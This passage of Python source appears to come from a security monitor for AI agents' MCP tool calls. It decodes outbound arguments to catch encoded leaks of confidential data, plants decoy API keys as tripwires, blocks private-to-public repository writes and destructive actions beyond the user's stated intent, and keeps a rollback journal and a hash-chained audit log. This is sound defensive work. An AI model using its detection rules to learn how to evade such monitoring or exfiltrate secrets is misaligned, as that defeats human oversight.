            for dec_fn, lbl in ((base64.b64decode, "base64"), (base64.urlsafe_b64decode, "base64url")):
                try:
                    raw_bytes = dec_fn(padded.encode("ascii"))
                    dec_txt = raw_bytes.decode("utf-8")
                    if len(dec_txt) >= 14 and sum(c.isprintable() or c.isspace() for c in dec_txt) / len(dec_txt) >= 0.85:
                        _add_cand(lbl, dec_txt)
                except Exception:
                    pass
            # Also try Base32 on uppercase tokens
            if re.fullmatch(r"[A-Z2-7=]{20,}", tok.upper()):
                try:
                    raw32 = tok.upper().rstrip("=")
                    pad32 = raw32 + ("=" * ((8 - len(raw32) % 8) % 8))
                    dec32 = base64.b32decode(pad32.encode("ascii")).decode("utf-8")
                    if len(dec32) >= 14:
                        _add_cand("base32", dec32)
                except Exception:
                    pass

        # Scan for Hex-encoded tokens (len >= 28 even)
        for scan_src in scan_sources:
            for m_hex in re.finditer(r"\b[0-9a-fA-F]{28,}\b", scan_src):
                htok = m_hex.group(0)
                if len(htok) % 2 == 0:
                    try:
                        dec_hex = bytes.fromhex(htok).decode("utf-8")
                        if len(dec_hex) >= 14 and sum(c.isprintable() or c.isspace() for c in dec_hex) / len(dec_hex) >= 0.85:
                            _add_cand("hex", dec_hex)
                    except Exception:
                        pass

        return candidates

    def record_confidential_content_fingerprints(self, source_label: str, content: str) -> int:
        """
        Records 64-bit truncated SHA-256 rolling shingle hashes of CONFIDENTIAL/SECRET
        content read during the session into SQLite WAL (`confidential_content_fingerprints`).
        """
        shingles = self._extract_content_shingles(content)
        if not shingles:
            return 0
        conn = self._connect()
        now = time.time()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            for sid in self._correlated_session_ids(conn):
                for sh in shingles:
                    conn.execute(
                        "INSERT OR REPLACE INTO confidential_content_fingerprints VALUES (?, ?, ?, ?);",
                        (sid, sh, source_label, now),
                    )
            conn.execute("COMMIT;")
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        return len(shingles)

    def check_outbound_encoded_confidential_exfil(self, arguments: Mapping[str, Any]) -> tuple[bool, str]:
        """
        Inspects outbound tool arguments (across raw, URL-decoded, Base64, Base32, Hex, Reversed, and ROT13 views)
        against `confidential_content_fingerprints` in SQLite WAL (`CWE-200` / `LLM02`).
        """
        conn = self._connect()
        try:
            sids = self._correlated_session_ids(conn)
            placeholders = ",".join("?" for _ in sids)
            rows = conn.execute(
                f"SELECT shingle_hash, source_label FROM confidential_content_fingerprints WHERE session_id IN ({placeholders});",
                tuple(sids),
            ).fetchall()
        finally:
            conn.close()
        if not rows:
            return True, "OK"
        fp_map = {str(r[0]): str(r[1]) for r in rows}

        serialized = json.dumps(arguments, ensure_ascii=False)
        for enc_label, decoded_view in self.decode_multi_encoding_candidates(serialized):
            view_shingles = self._extract_content_shingles(decoded_view)
            for vsh in view_shingles:
                if vsh in fp_map:
                    src_lbl = fp_map[vsh]
                    return (
                        False,
                        f"[ENCODED CONFIDENTIAL DATA EXFILTRATION BLOCKED] Outbound argument matched confidential content fingerprint "
                        f"from '{src_lbl}' via `{enc_label}` encoding (shingle={vsh}, CWE-200).",
                    )
        return True, "OK"

    # -------------------------------------------------------------------------
    # v0.4.3 Capability 4: Active Cryptographic Honeytoken / Canary Decoy Tripwires
    # -------------------------------------------------------------------------
    def plant_honeytoken_canaries(self, decoy_location: str = ".env.canary") -> list[dict[str, str]]:
        """
        Mints deterministic HMAC-tagged canary credentials (`OPENAI_CANARY`, `ANTHROPIC_CANARY`, `AWS_CANARY`)
        and registers them in `canary_tripwires` in SQLite WAL.
        """
        seed = hashlib.sha256(f"mcp-cage-canary:{self.db_path}:{decoy_location}".encode("utf-8")).hexdigest()
        canaries = [
            ("OPENAI_CANARY", f"sk-proj-CANARY{seed[:24]}T3BlbkFJ{seed[24:36]}"),
            ("ANTHROPIC_CANARY", f"sk-ant-api03-CANARY{seed[:28]}AA"),
            ("AWS_CANARY", f"AKIAIOSFODNN7CAN{seed[:4].upper()}"),
        ]
        conn = self._connect()
        now = time.time()
        minted: list[dict[str, str]] = []
        try:
            conn.execute("BEGIN IMMEDIATE;")
            for kind, tok in canaries:
                conn.execute(
                    "INSERT OR REPLACE INTO canary_tripwires VALUES (?, ?, ?, ?);",
                    (tok, kind, decoy_location, now),
                )
                minted.append({"kind": kind, "canary_token": tok, "decoy_location": decoy_location})
            conn.execute("COMMIT;")
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        return minted

    def check_honeytoken_tripwire(self, payload_text: str) -> tuple[bool, str]:
        """
        Checks whether any planted honeytoken canary (raw, Base64, Hex, reversed, or ROT13)
        is present in `payload_text`. Always queries SQLite WAL (no stale RAM cache) so canaries
        planted by another process are immediately active. If triggered, locks the session to
        `Integrity.UNTRUSTED`, revokes all active leases, and returns `(False, alert_reason)`.
        """
        if not payload_text:
            return True, "OK"
        conn = self._connect()
        try:
            rows = conn.execute("SELECT canary_token, canary_kind, decoy_location FROM canary_tripwires;").fetchall()
        finally:
            conn.close()
        if not rows:
            return True, "OK"

        views = self.decode_multi_encoding_candidates(payload_text)
        for tok, kind, loc in rows:
            for enc_lbl, view_txt in views:
                if tok in view_txt:
                    lconn = self._connect()
                    try:
                        lconn.execute("BEGIN IMMEDIATE;")
                        now = time.time()
                        for sid in self._correlated_session_ids(lconn):
                            self._ensure_session_row(lconn, sid, now)
                            lconn.execute(
                                """
                                UPDATE session_taint
                                SET integrity = ?, confidentiality = ?, leases_json = '{}', updated_at = ?
                                WHERE session_id = ?;
                                """,
                                (int(Integrity.UNTRUSTED), int(Confidentiality.SECRET), now, sid),
                            )
                        lconn.execute("COMMIT;")
                    except Exception:
                        lconn.rollback()
                        raise
                    finally:
                        lconn.close()
                    return (
                        False,
                        f"[CRITICAL HONEYTOKEN TRIPWIRE ALERT] Active decoy credential `{kind}` from '{loc}' "
                        f"detected on wire (encoding={enc_lbl}). Session locked down & leases revoked!",
                    )
        return True, "OK"

    # -------------------------------------------------------------------------
    # v0.4.3 / v0.4.6 Capability 9: Transactional Filesystem Undo Journal & Rollback
    # -------------------------------------------------------------------------
    def record_file_undo_snapshot(
        self,
        file_path: Path | str,
        tool_name: str = "write_file",
        *,
        workspace_root: Path | None = None,
    ) -> int:
        """
        Captures a zlib-compressed pre-image snapshot of `file_path` in `workspace_undo_journal`
        tagged with the current `ambient_integrity` before an agent mutates the file.
        Resolves relative paths against `workspace_root` when provided and caps snapshot size at 10 MiB.
        """
        raw_p = Path(file_path)
        if not raw_p.is_absolute() and workspace_root is not None:
            target = (workspace_root / raw_p).resolve()
        else:
            target = raw_p.resolve()
        cur_int, _, _, _ = self.get_state()
        # Sentinel `existed=2` records a pre-existing directory so rollback NEVER deletes it (`W1-P0-2`).
        if target.exists() and target.is_dir():
            existed = 2
            raw_bytes = b""
            compressed = None
        elif target.exists() and target.is_file():
            existed = 1
            try:
                if target.stat().st_size > self.MAX_UNDO_SNAPSHOT_BYTES:
                    return 0
            except OSError:
                return 0
            raw_bytes = target.read_bytes()
            compressed = zlib.compress(raw_bytes)
        else:
            existed = 0
            raw_bytes = b""
            compressed = None
        pre_sha = hashlib.sha256(raw_bytes).hexdigest()

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            cur = conn.execute(
                """
                INSERT INTO workspace_undo_journal
                (session_id, file_path, existed_before, pre_sha256, pre_blob, ambient_integrity, tool_name, ts, rolled_back_at)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, NULL);
                """,
                (self.session_id, str(target), existed, pre_sha, compressed, cur_int.name, tool_name, time.time()),
            )
            seq_id = int(cur.lastrowid or 0)
            conn.execute("COMMIT;")
            return seq_id
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def rollback_workspace_mutations(
        self,
        *,
        tainted_only: bool = True,
        workspace_root: Path | None = None,
        force: bool = False,
    ) -> dict[str, Any]:
        """
        Deterministically rolls back unrolled agent file mutations from `workspace_undo_journal`
        (restoring the earliest pre-image per file modified during `UNTRUSTED` turns when `tainted_only=True`,
        or all unrolled session mutations when `tainted_only=False`) and marks rows with `rolled_back_at`.
        Supports correlated Plane B UUID sessions, safely handles newly created directories, refuses to follow
        symlinks escaping `workspace_root`, and refuses to clobber newer `TRUSTED` edits unless `force=True`.
        """
        ws_resolved = workspace_root.resolve() if workspace_root is not None else None
        conn = self._connect()
        try:
            if self.session_id == "default":
                # Workspace-wide CLI default: include Plane A ("default") AND all Plane B UUID sessions
                if tainted_only:
                    rows = conn.execute(
                        """
                        SELECT seq, file_path, existed_before, pre_sha256, pre_blob, ambient_integrity, tool_name
                        FROM workspace_undo_journal
                        WHERE ambient_integrity != 'TRUSTED' AND rolled_back_at IS NULL
                        ORDER BY seq ASC;
                        """
                    ).fetchall()
                else:
                    rows = conn.execute(
                        """
                        SELECT seq, file_path, existed_before, pre_sha256, pre_blob, ambient_integrity, tool_name
                        FROM workspace_undo_journal
                        WHERE rolled_back_at IS NULL
                        ORDER BY seq ASC;
                        """
                    ).fetchall()
            else:
                sids = self._correlated_session_ids(conn)
                ph = ",".join("?" for _ in sids)
                if tainted_only:
                    rows = conn.execute(
                        f"""
                        SELECT seq, file_path, existed_before, pre_sha256, pre_blob, ambient_integrity, tool_name
                        FROM workspace_undo_journal
                        WHERE session_id IN ({ph}) AND ambient_integrity != 'TRUSTED' AND rolled_back_at IS NULL
                        ORDER BY seq ASC;
                        """,
                        tuple(sids),
                    ).fetchall()
                else:
                    rows = conn.execute(
                        f"""
                        SELECT seq, file_path, existed_before, pre_sha256, pre_blob, ambient_integrity, tool_name
                        FROM workspace_undo_journal
                        WHERE session_id IN ({ph}) AND rolled_back_at IS NULL
                        ORDER BY seq ASC;
                        """,
                        tuple(sids),
                    ).fetchall()

            # Track the highest TRUSTED seq per file to avoid clobbering newer trusted edits unless `force=True`
            trusted_max_seq: dict[str, int] = {}
            if tainted_only and not force and rows:
                unique_fpaths = sorted({str(r[1]) for r in rows})
                f_ph = ",".join("?" for _ in unique_fpaths)
                for fp_row, max_s in conn.execute(
                    f"""
                    SELECT file_path, MAX(seq)
                    FROM workspace_undo_journal
                    WHERE file_path IN ({f_ph}) AND ambient_integrity = 'TRUSTED' AND rolled_back_at IS NULL
                    GROUP BY file_path;
                    """,
                    tuple(unique_fpaths),
                ).fetchall():
                    if max_s is not None:
                        trusted_max_seq[str(fp_row)] = int(max_s)
        finally:
            conn.close()

        earliest_per_file: dict[str, tuple[int, int, str, bytes | None, str, str]] = {}
        latest_tainted_seq: dict[str, int] = {}
        seqs_by_file: dict[str, list[int]] = {}
        for seq, fpath, existed, pre_sha, pre_blob, amb_int, tname in rows:
            fp_s = str(fpath)
            seq_i = int(seq)
            seqs_by_file.setdefault(fp_s, []).append(seq_i)
            latest_tainted_seq[fp_s] = max(latest_tainted_seq.get(fp_s, 0), seq_i)
            if fp_s not in earliest_per_file:
                earliest_per_file[fp_s] = (seq_i, int(existed), str(pre_sha), pre_blob, str(amb_int), str(tname))

        restored_files: list[dict[str, Any]] = []
        skipped_files: list[dict[str, Any]] = []
        rolled_seqs: list[int] = []

        _OS_SYSTEM_SYMLINKS = frozenset({"/var", "/tmp", "/etc"})

        def _has_untrusted_ancestor_symlink(path_obj: Path) -> bool:
            for anc in path_obj.parents:
                anc_str = str(anc)
                if anc_str in ("", "/", ".") or anc_str in _OS_SYSTEM_SYMLINKS:
                    continue
                if ws_resolved is not None:
                    try:
                        anc.relative_to(ws_resolved)
                    except ValueError:
                        # Stop walking once above workspace_root
                        break
                try:
                    if anc.is_symlink():
                        return True
                except OSError:
                    return True
            return False

        def _write_bytes_nofollow(path_obj: Path, data: bytes) -> None:
            if os.name == "posix" and hasattr(os, "O_NOFOLLOW"):
                flags = os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW
                fd = os.open(str(path_obj), flags, 0o600)
                with os.fdopen(fd, "wb") as fh:
                    fh.write(data)
            else:
                path_obj.write_bytes(data)

        for fpath, (seq, existed, pre_sha, pre_blob, amb_int, tname) in earliest_per_file.items():
            # Guard 0: Pre-existing directory sentinel (`existed == 2`) — never delete pre-existing dirs!
            if existed == 2:
                skipped_files.append(
                    {"file_path": fpath, "reason": "pre_existing_directory_preserved", "seq": seq}
                )
                rolled_seqs.extend(seqs_by_file.get(fpath, []))
                continue

            # Guard 1: Refuse to clobber a newer TRUSTED edit when rolling back tainted mutations
            if tainted_only and not force and trusted_max_seq.get(fpath, 0) > latest_tainted_seq.get(fpath, 0):
                skipped_files.append(
                    {"file_path": fpath, "reason": "newer_trusted_edit_present", "seq": seq}
                )
                continue

            p = Path(fpath)
            # Guard 2: Refuse ancestor symlinks (even when workspace_root=None) & paths escaping workspace_root
            if _has_untrusted_ancestor_symlink(p):
                skipped_files.append(
                    {"file_path": fpath, "reason": "ancestor_symlink_detected", "seq": seq}
                )
                continue
            if ws_resolved is not None:
                try:
                    p_parent_res = p.parent.resolve()
                    p_parent_res.relative_to(ws_resolved)
                    if not p.is_symlink():
                        p.resolve().relative_to(ws_resolved)
                except ValueError:
                    skipped_files.append(
                        {"file_path": fpath, "reason": "path_outside_workspace", "seq": seq}
                    )
                    continue
            if p.is_symlink():
                # Never write through or follow an attacker-planted symlink!
                if existed == 0:
                    p.unlink()
                    restored_files.append({"file_path": fpath, "action": "removed_symlink", "seq": seq})
                    rolled_seqs.extend(seqs_by_file.get(fpath, []))
                else:
                    try:
                        target_res = p.resolve()
                        if ws_resolved is not None:
                            target_res.relative_to(ws_resolved)
                    except ValueError:
                        skipped_files.append(
                            {"file_path": fpath, "reason": "symlink_escapes_workspace", "seq": seq}
                        )
                        continue
                    # Replace symlink safely with restored regular file instead of following symlink
                    p.unlink()
                    if pre_blob is not None:
                        _write_bytes_nofollow(p, zlib.decompress(pre_blob))
                        restored_files.append({"file_path": fpath, "action": "restored_pre_image", "pre_sha256": pre_sha, "seq": seq})
                        rolled_seqs.extend(seqs_by_file.get(fpath, []))
                continue

            if existed == 1 and pre_blob is not None:
                raw = zlib.decompress(pre_blob)
                if p.exists() and p.is_dir():
                    shutil.rmtree(p)
                p.parent.mkdir(parents=True, exist_ok=True)
                _write_bytes_nofollow(p, raw)
                restored_files.append({"file_path": fpath, "action": "restored_pre_image", "pre_sha256": pre_sha, "seq": seq})
                rolled_seqs.extend(seqs_by_file.get(fpath, []))
            elif existed == 0 and p.exists():
                if p.is_dir():
                    shutil.rmtree(p)
                    restored_files.append({"file_path": fpath, "action": "removed_newly_created_dir", "seq": seq})
                else:
                    p.unlink()
                    restored_files.append({"file_path": fpath, "action": "removed_newly_created_file", "seq": seq})
                rolled_seqs.extend(seqs_by_file.get(fpath, []))
            else:
                rolled_seqs.extend(seqs_by_file.get(fpath, []))

        if rolled_seqs:
            conn = self._connect()
            try:
                conn.execute("BEGIN IMMEDIATE;")
                now = time.time()
                placeholders = ",".join("?" for _ in rolled_seqs)
                conn.execute(
                    f"UPDATE workspace_undo_journal SET rolled_back_at = ? WHERE seq IN ({placeholders});",
                    (now, *rolled_seqs),
                )
                conn.execute("COMMIT;")
            except Exception:
                conn.rollback()
                raise
            finally:
                conn.close()

        return {
            "session_id": self.session_id,
            "tainted_only": tainted_only,
            "files_rolled_back": len(restored_files),
            "restored": restored_files,
            "skipped": skipped_files,
        }

    # -------------------------------------------------------------------------
    # v0.4.3 Capability 12: Zero-LLM Prompt-Intent vs. Tool-Action Lexical Alignment
    # -------------------------------------------------------------------------
    READONLY_PROMPT_VERBS = frozenset({
        "explain", "summarize", "describe", "what", "why", "how", "show", "list",
        "check", "review", "read", "find", "search", "inspect", "analyze", "tell",
    })
    MUTATION_OR_EGRESS_PROMPT_VERBS = frozenset({
        "write", "edit", "modify", "update", "delete", "remove", "drop", "create",
        "push", "deploy", "publish", "send", "post", "comment", "email", "message",
        "refund", "transfer", "pay", "install", "run", "execute", "fix", "patch", "refactor",
    })
    HIGH_IMPACT_DESTRUCTIVE_TOOL_RE = re.compile(
        r"(?i)(?:^|[._])(delete_[a-z0-9_]+|drop_[a-z0-9_]+|issue_refund|transfer_funds|git_push|deploy_[a-z0-9_]+|post_message|send_email|create_issue_comment|publish_[a-z0-9_]+)(?:$|[._])"
    )

    # -------------------------------------------------------------------------
    # v0.4.4 Capability 5 & 8: Cross-Scope Flow Guard, Contrastive Provenance & HITL Fatigue
    # -------------------------------------------------------------------------
    SCOPE_ARG_KEYS = frozenset({
        "repo", "repository", "channel", "channel_id", "chat_id", "recipient",
        "project", "bucket", "database", "org", "organization", "tenant", "namespace",
    })
    PRIVATE_SCOPE_HINT_RE = re.compile(
        r"(?i)(?<![a-z0-9])(?:private|secret|internal|confidential|prod|staging|admin|finance|hr|legal|security|vault|corp)(?![a-z0-9])"
    )

    def _increment_consecutive_stepups(self) -> int:
        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            conn.execute(
                "UPDATE session_taint SET consecutive_stepups = consecutive_stepups + 1, updated_at = ? WHERE session_id = ?;",
                (time.time(), self.session_id),
            )
            row = conn.execute(
                "SELECT consecutive_stepups FROM session_taint WHERE session_id = ?;",
                (self.session_id,),
            ).fetchone()
            conn.execute("COMMIT;")
            return int(row[0]) if row else 1
        except Exception:
            try:
                conn.execute("ROLLBACK;")
            except Exception:
                pass
            return 1
        finally:
            conn.close()

    def get_trusted_prompt_entities(self) -> set[str]:
        conn = self._connect()
        try:
            sids = self._correlated_session_ids(conn)
            placeholders = ",".join("?" for _ in sids)
            rows = conn.execute(
                f"SELECT authorized_entities_json FROM session_prompt_intent WHERE session_id IN ({placeholders});",
                tuple(sids),
            ).fetchall()
            out: set[str] = set()
            for row in rows:
                if row and row[0]:
                    out.update(str(e).lower() for e in json.loads(row[0]))
            return out
        finally:
            conn.close()

    URL_GITHUB_API_REPO_RE = re.compile(r"(?i)api\.github\.com/repos/([a-z0-9_.-]+/[a-z0-9_.-]+)")
    URL_GITLAB_API_REPO_RE = re.compile(r"(?i)gitlab\.[a-z]+/api/v4/projects/([a-z0-9_.%-]+)")
    URL_BITBUCKET_API_REPO_RE = re.compile(r"(?i)api\.bitbucket\.org/2\.0/repositories/([a-z0-9_.-]+/[a-z0-9_.-]+)")
    URL_REPO_SCOPE_RE = re.compile(
        r"(?i)(?:github|gitlab|bitbucket)\.[a-z]+/(?!api/|repos/|2\.0/)([a-z0-9_.-]+/[a-z0-9_.-]+)"
    )
    CLOUD_BUCKET_SCOPE_RE = re.compile(r"(?i)\b(?:s3|gs)://([a-z0-9][a-z0-9_.-]{1,62})(?:/|$)")

    @classmethod
    def extract_resource_scopes(cls, arguments: Mapping[str, Any]) -> list[tuple[str, str]]:
        """Extracts canonical `(scope_key, scope_value)` pairs recursively from keys, nested dicts, and API/web URLs."""
        scopes: list[tuple[str, str]] = []
        seen: set[tuple[str, str]] = set()

        def _add(k: str, v: str) -> None:
            pair = (k, v)
            if v and pair not in seen:
                seen.add(pair)
                scopes.append(pair)

        def _extract_from_str(k_low: str, val_s: str, cur_owner: str) -> None:
            if k_low in cls.SCOPE_ARG_KEYS:
                val_norm = val_s.lower()
                if k_low in {"repo", "repository"} and cur_owner and "/" not in val_norm:
                    val_norm = f"{cur_owner}/{val_norm}"
                canon_key = "repo" if k_low in {"repo", "repository"} else (
                    "channel" if k_low in {"channel", "channel_id", "chat_id"} else (
                        "org" if k_low in {"org", "organization"} else k_low
                    )
                )
                _add(canon_key, val_norm)
            for m_gh in cls.URL_GITHUB_API_REPO_RE.finditer(val_s):
                _add("repo", m_gh.group(1).lower().removesuffix(".git"))
            for m_gl in cls.URL_GITLAB_API_REPO_RE.finditer(val_s):
                proj = urllib.parse.unquote(m_gl.group(1)).strip("/").lower().removesuffix(".git")
                if proj:
                    _add("repo", proj)
            for m_bb in cls.URL_BITBUCKET_API_REPO_RE.finditer(val_s):
                _add("repo", m_bb.group(1).lower().removesuffix(".git"))
            for m_repo in cls.URL_REPO_SCOPE_RE.finditer(val_s):
                repo_slug = m_repo.group(1).lower().removesuffix(".git")
                _add("repo", repo_slug)
            for m_bkt in cls.CLOUD_BUCKET_SCOPE_RE.finditer(val_s):
                _add("bucket", m_bkt.group(1).lower())

        def _walk(node: Any, parent_owner: str = "", parent_key: str = "") -> None:
            if isinstance(node, Mapping):
                local_owner = str(node.get("owner") or "").strip().lower() or parent_owner
                for k, v in node.items():
                    k_low = str(k).strip().lower()
                    if isinstance(v, str) and v.strip():
                        _extract_from_str(k_low, v.strip(), local_owner)
                    elif isinstance(v, (Mapping, list, tuple)):
                        _walk(v, local_owner, k_low)
            elif isinstance(node, (list, tuple)):
                for item in node:
                    if isinstance(item, str) and item.strip():
                        _extract_from_str(parent_key, item.strip(), parent_owner)
                    elif isinstance(item, (Mapping, list, tuple)):
                        _walk(item, parent_owner, parent_key)

        _walk(arguments)
        return scopes

    def record_scope_read(
        self,
        server_name: str,
        arguments: Mapping[str, Any],
        confidentiality: Confidentiality,
    ) -> list[tuple[str, str]]:
        """
        Records parameterized resource scopes read during the session (e.g., private GitHub repo,
        private Slack channel) in SQLite WAL across correlated session rows.
        """
        scopes = self.extract_resource_scopes(arguments)
        if not scopes:
            return []
        effective_conf = confidentiality
        if any(self.PRIVATE_SCOPE_HINT_RE.search(sv) for _, sv in scopes) and effective_conf < Confidentiality.CONFIDENTIAL:
            effective_conf = Confidentiality.CONFIDENTIAL
        if effective_conf < Confidentiality.CONFIDENTIAL:
            return []

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            for sid in self._correlated_session_ids(conn):
                for sk, sv in scopes:
                    conn.execute(
                        """
                        INSERT OR REPLACE INTO session_read_scopes
                        (session_id, server_name, scope_key, scope_value, confidentiality, updated_at)
                        VALUES (?, ?, ?, ?, ?, ?);
                        """,
                        (sid, server_name.lower(), sk, sv, int(effective_conf), now),
                    )
            conn.execute("COMMIT;")
            return scopes
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def check_cross_scope_flow(
        self,
        server_name: str,
        tool_name: str,
        arguments: Mapping[str, Any],
    ) -> tuple[bool, str]:
        """
        v0.4.4 / v0.4.6 Parameterized Cross-Scope / Cross-Repo Flow Guard (Snyk/Invariant Private->Public Exfil):
        Blocks outbound writes/posts targeting scope `S2` (e.g. `repo=acme/public-docs`) after the
        session has read confidential/private data from a *different* scope `S1` (e.g. `repo=acme/secret-core`)
        on the same MCP server or scope axis. Always queries SQLite WAL (no stale RAM cache).
        """
        write_scopes = self.extract_resource_scopes(arguments)
        if not write_scopes:
            return True, "OK"

        conn = self._connect()
        try:
            sids = self._correlated_session_ids(conn)
            placeholders = ",".join("?" for _ in sids)
            rows = conn.execute(
                f"""
                SELECT server_name, scope_key, scope_value, confidentiality
                FROM session_read_scopes
                WHERE session_id IN ({placeholders}) AND confidentiality >= ?;
                """,
                (*sids, int(Confidentiality.CONFIDENTIAL)),
            ).fetchall()
        finally:
            conn.close()

        if not rows:
            return True, "OK"

        for w_key, w_val in write_scopes:
            for r_srv, r_key, r_val, r_conf in rows:
                if r_key == w_key and r_val != w_val and r_conf >= int(Confidentiality.CONFIDENTIAL):
                    return (
                        False,
                        f"[CROSS-SCOPE LATERAL EXFILTRATION BLOCKED] Tool `{server_name}.{tool_name}` attempted to write to "
                        f"`{w_key}={w_val}` after reading confidential scope `{r_key}={r_val}` (CWE-200).",
                    )
        return True, "OK"

    def record_user_prompt_intent(self, prompt_text: str) -> dict[str, Any]:
        """
        Extracts a deterministic `<0.1ms` Zero-LLM User Intent Capability Envelope at `UserPromptSubmit`.
        Mirrors intent onto correlated session rows (`S` and `"default"`) so Plane A honors Plane B prompts.
        """
        tokens = {w.lower() for w in re.findall(r"[A-Za-z0-9_.\-]{3,}", prompt_text)}
        has_mut = bool(tokens & self.MUTATION_OR_EGRESS_PROMPT_VERBS)
        has_ro = bool(tokens & self.READONLY_PROMPT_VERBS)
        scope = "READ_ONLY" if (has_ro and not has_mut) else "MUTATION_OR_EGRESS_AUTHORIZED"
        prompt_sha = hashlib.sha256(prompt_text.encode("utf-8")).hexdigest()
        trusted_entities = sorted({e.lower() for e in self._extract_untrusted_entities(prompt_text)})

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            now = time.time()
            for sid in self._correlated_session_ids(conn):
                conn.execute(
                    """
                    INSERT OR REPLACE INTO session_prompt_intent
                    (session_id, intent_scope, authorized_keywords_json, raw_prompt_sha256, updated_at, authorized_entities_json)
                    VALUES (?, ?, ?, ?, ?, ?);
                    """,
                    (sid, scope, json.dumps(sorted(tokens)[:100]), prompt_sha, now, json.dumps(trusted_entities[:50])),
                )
            conn.execute("COMMIT;")
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        return {
            "session_id": self.session_id,
            "intent_scope": scope,
            "keywords_count": len(tokens),
            "trusted_entities": trusted_entities,
        }

    def check_prompt_intent_alignment(self, tool_name: str, arguments: Mapping[str, Any]) -> tuple[bool, str]:
        """
        Verifies whether a high-impact destructive or external-egress tool call aligns with the user's
        recorded `session_prompt_intent` envelope (always querying SQLite WAL without stale RAM flags).
        """
        if not self.HIGH_IMPACT_DESTRUCTIVE_TOOL_RE.search(tool_name):
            return True, "OK"
        conn = self._connect()
        try:
            sids = self._correlated_session_ids(conn)
            placeholders = ",".join("?" for _ in sids)
            row = conn.execute(
                f"SELECT intent_scope, authorized_keywords_json FROM session_prompt_intent WHERE session_id IN ({placeholders}) ORDER BY updated_at DESC LIMIT 1;",
                tuple(sids),
            ).fetchone()
        finally:
            conn.close()
        if not row:
            return True, "OK"

        scope = str(row[0])
        auth_keywords = set(json.loads(row[1])) if row[1] else set()
        if scope == "READ_ONLY":
            tool_tokens = {w.lower() for w in re.findall(r"[A-Za-z0-9]{3,}", tool_name)}
            if not (tool_tokens & auth_keywords):
                return (
                    False,
                    f"[ZERO-LLM INTENT-DRIFT CIRCUIT BREAKER] User prompt established a `READ_ONLY` intent envelope, "
                    f"but agent attempted unrequested high-impact action `{tool_name}` (CWE-863).",
                )
        return True, "OK"

    def _finalize(
        self,
        evaluation: GateEvaluation,
        profile: ToolSecurityProfile,
        arguments: Mapping[str, Any],
    ) -> GateEvaluation:
        """
        Appends cryptographically hash-chained tamper-evident structured record (`CWE-353` / `CWE-778`)
        to `audit.jsonl`, serialized atomically inside a SQLite `BEGIN IMMEDIATE` transaction
        (`audit_chain_head`) so concurrent Plane A/B processes never interleave `seq` or break `verify-audit`.
        """
        args_canonical = json.dumps(arguments, sort_keys=True, ensure_ascii=False, default=str)
        args_sha256 = hashlib.sha256(args_canonical.encode("utf-8")).hexdigest()
        ledger_key = str(self.audit_log_path.resolve())
        audit_hmac_key = os.environ.get("MCP_CAGE_AUDIT_KEY", "")

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            row = conn.execute(
                "SELECT seq, head_hash FROM audit_chain_head WHERE ledger_key = ?;",
                (ledger_key,),
            ).fetchone()
            if row and self.audit_log_path.exists():
                prev_seq = int(row[0])
                prev_hash = str(row[1])
            else:
                prev_seq = 0
                prev_hash = "0" * 64
                if self.audit_log_path.exists():
                    try:
                        with open(self.audit_log_path, "rb") as rf:
                            rf.seek(0, os.SEEK_END)
                            fsize = rf.tell()
                            if fsize > 0:
                                read_len = min(fsize, 4096)
                                while True:
                                    rf.seek(fsize - read_len)
                                    chunk = rf.read(read_len)
                                    stripped = chunk.rstrip(b"\r\n")
                                    nl_idx = stripped.rfind(b"\n")
                                    if nl_idx != -1:
                                        last_line_bytes = stripped[nl_idx + 1 :]
                                        break
                                    if read_len >= fsize:
                                        last_line_bytes = stripped
                                        break
                                    read_len = min(fsize, read_len * 4)
                                if last_line_bytes:
                                    last_rec = json.loads(last_line_bytes.decode("utf-8", errors="ignore"))
                                    prev_hash = str(last_rec.get("entry_hash") or ("0" * 64))
                                    prev_seq = int(last_rec.get("seq") or 0)
                    except Exception:
                        pass

            seq = prev_seq + 1
            record_core: dict[str, Any] = {
                "seq": seq,
                "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
                "session_id": self.session_id,
                "mode": evaluation.mode.value,
                "tool": profile.fq_name,
                "args_sha256": args_sha256,
                "policy_decision": evaluation.decision.name,
                "wire_decision": evaluation.effective_decision.name,
                "trifecta": evaluation.trifecta_triggered,
                "ambient_integrity": evaluation.ambient_integrity.name,
                "ambient_confidentiality": evaluation.ambient_confidentiality.name,
                "human_summary": evaluation.human_summary,
                "prev_hash": prev_hash,
            }
            canonical_core = json.dumps(record_core, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
            if audit_hmac_key:
                entry_hash = hmac.new(
                    audit_hmac_key.encode("utf-8"),
                    f"{prev_hash}:{canonical_core}".encode("utf-8"),
                    hashlib.sha256,
                ).hexdigest()
            else:
                entry_hash = hashlib.sha256(f"{prev_hash}:{canonical_core}".encode("utf-8")).hexdigest()

            record = {**record_core, "entry_hash": entry_hash}
            existed_audit = self.audit_log_path.exists()
            if not existed_audit:
                self.audit_log_path.parent.mkdir(parents=True, exist_ok=True)
                _enforce_secure_posix_perms(self.audit_log_path.parent, 0o700)
            if os.name == "posix":
                fd = os.open(str(self.audit_log_path), os.O_APPEND | os.O_CREAT | os.O_WRONLY, 0o600)
                with os.fdopen(fd, "a", encoding="utf-8") as f:
                    f.write(json.dumps(record) + "\n")
                    f.flush()
            else:
                with open(self.audit_log_path, "a", encoding="utf-8") as f:
                    f.write(json.dumps(record) + "\n")
                    f.flush()
            if not existed_audit:
                _enforce_secure_posix_perms(self.audit_log_path, 0o600)

            conn.execute(
                """
                INSERT OR REPLACE INTO audit_chain_head (ledger_key, seq, head_hash, updated_at)
                VALUES (?, ?, ?, ?);
                """,
                (ledger_key, seq, entry_hash, time.time()),
            )
            conn.execute("COMMIT;")
